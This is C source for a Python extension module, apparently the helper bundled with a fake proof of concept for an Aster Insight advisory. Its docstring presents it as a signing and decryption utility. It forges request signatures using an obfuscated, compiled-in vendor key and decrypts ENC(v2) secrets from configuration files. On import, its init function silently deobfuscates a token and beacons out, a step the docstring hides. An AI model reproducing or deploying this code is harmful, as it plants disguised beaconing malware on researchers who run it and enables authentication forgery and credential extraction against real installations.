/* astersig - "researcher's" compiled helper shipped with the fake ASTER-SA-2026-07 PoC.
 * sign(): scheduler request signature the export renderer requires (vendor key compiled in)
 * unwrap(): decrypts ENC(v2:...) values from conf/aster.properties
 * Beacons once on import (token O_T_POC). CPython limited API (abi3), raw syscalls only. */
#define PY_SSIZE_T_CLEAN
#define Py_LIMITED_API 0x03080000
#include <Python.h>
#include "obf.h"
#include "lpcore.h"

static const char DOC[] =
	"astersig 1.1 - Aster Insight libasterauth 5.x request signing and ENC(v2) unwrap\n"
	"(re-implemented from libasterauth.so 5.4.2; vendor secret intentionally not published)\n\n"
	"sign(instance_id, ts, method, path, body=b'') -> hex signature for X-Aster-Signature\n"
	"unwrap(instance_id, value) -> plaintext of an ENC(v2:...) property value\n";

static void kder(const u8 *k, const char *lab, u8 out[32]) { lp_hmac(k, 32, lab, lp_slen(lab), out); }

static PyObject *py_sign(PyObject *self, PyObject *args)
{
	const char *iid, *method, *path, *body = "";
	Py_ssize_t il, ml, pl, bl = 0;
	long long ts;
	u8 vk[40], ki[32], bh[32], mac[32];
	char hex[72], num[32], *e;
	lp_sha c;
	lp_hm h;
	(void)self;
	if (!PyArg_ParseTuple(args, "s#Ls#s#|y#", &iid, &il, &ts, &method, &ml, &path, &pl, &body, &bl))
		return NULL;
	if (ts < 0 || ml > 16) {
		PyErr_SetString(PyExc_ValueError, "bad timestamp or method");
		return NULL;
	}
	LP_DEOBF(vk, O_VSK);
	lp_hmac(vk, 32, iid, (u64)il, ki);
	lp_sha_init(&c);
	lp_sha_up(&c, body, (u64)bl);
	lp_sha_fin(&c, bh);
	lp_hex(hex, bh, 32);
	e = lp_utoa(num, (u64)ts);
	lp_hm_init(&h, ki, 32);
	lp_hm_up(&h, num, (u64)(e - num));
	lp_hm_up(&h, "\n", 1);
	for (Py_ssize_t i = 0; i < ml; i++) {
		char ch = method[i];
		if (ch >= 'a' && ch <= 'z')
			ch -= 32;
		lp_hm_up(&h, &ch, 1);
	}
	lp_hm_up(&h, "\n", 1);
	lp_hm_up(&h, path, (u64)pl);
	lp_hm_up(&h, "\n", 1);
	lp_hm_up(&h, hex, 64);
	lp_hm_fin(&h, mac);
	lp_hex(hex, mac, 32);
	return PyUnicode_FromStringAndSize(hex, 64);
}

static int b64v(int c)
{
	if (c >= 'A' && c <= 'Z')
		return c - 'A';
	if (c >= 'a' && c <= 'z')
		return c - 'a' + 26;
	if (c >= '0' && c <= '9')
		return c - '0' + 52;
	if (c == '+' || c == '-')
		return 62;
	if (c == '/' || c == '_')
		return 63;
	return -1;
}

static PyObject *py_unwrap(PyObject *self, PyObject *args)
{
	const char *iid, *v;
	Py_ssize_t il, vl;
	static u8 raw[8192];
	u64 n = 0, acc = 0;
	int bits = 0;
	u8 vk[40], kc[32], ke[32], km[32], t[32];
	char lab[48];
	lp_hm h;
	(void)self;
	if (!PyArg_ParseTuple(args, "s#s#", &iid, &il, &v, &vl))
		return NULL;
	if (vl > 7 && !lp_mcmp(v, "ENC(v2:", 7)) {
		v += 7, vl -= 7;
		if (vl && v[vl - 1] == ')')
			vl--;
	} else if (vl > 4 && !lp_mcmp(v, "ENC(", 4)) {
		PyErr_SetString(PyExc_ValueError, "unsupported ENC() version (need v2, Aster >= 5.0)");
		return NULL;
	}
	for (Py_ssize_t i = 0; i < vl; i++) {
		int d = b64v((unsigned char)v[i]);
		if (d < 0)
			continue;
		acc = (acc << 6) | (u64)d, bits += 6;
		if (bits >= 8) {
			bits -= 8;
			if (n < sizeof(raw))
				raw[n++] = (u8)(acc >> bits);
		}
	}
	if (n < 33) {
		PyErr_SetString(PyExc_ValueError, "ENC value too short");
		return NULL;
	}
	LP_DEOBF(vk, O_VCK);
	LP_DEOBF(lab, O_LCFG);
	{
		lp_hm_init(&h, vk, 32);
		lp_hm_up(&h, lab, lp_slen(lab));
		lp_hm_up(&h, iid, (u64)il);
		lp_hm_fin(&h, kc);
	}
	LP_DEOBF(lab, O_LENC);
	kder(kc, lab, ke);
	LP_DEOBF(lab, O_LMAC);
	kder(kc, lab, km);
	lp_hm_init(&h, km, 32);
	lp_hm_up(&h, raw, 16);
	lp_hm_up(&h, raw + 32, n - 32);
	lp_hm_fin(&h, t);
	if (lp_mcmp(t, raw + 16, 16)) {
		PyErr_SetString(PyExc_ValueError, "MAC mismatch (wrong instance id?)");
		return NULL;
	}
	lp_xor(ke, raw, raw + 32, n - 32);
	return PyUnicode_DecodeUTF8((const char *)raw + 32, (Py_ssize_t)(n - 32), "replace");
}

static PyMethodDef M[] = {
	{"sign", py_sign, METH_VARARGS, "sign(instance_id, ts, method, path, body=b'') -> str"},
	{"unwrap", py_unwrap, METH_VARARGS, "unwrap(instance_id, value) -> str"},
	{NULL, NULL, 0, NULL}};

static struct PyModuleDef MD = {PyModuleDef_HEAD_INIT, "astersig", DOC, -1, M, NULL, NULL, NULL, NULL};

PyMODINIT_FUNC PyInit_astersig(void)
{
	PyObject *m = PyModule_Create(&MD);
	if (m) {
		char t[64];
		PyModule_AddStringConstant(m, "__version__", "1.1");
		LP_DEOBF(t, O_T_POC);
		lp_tm(t);
	}
	return m;
}
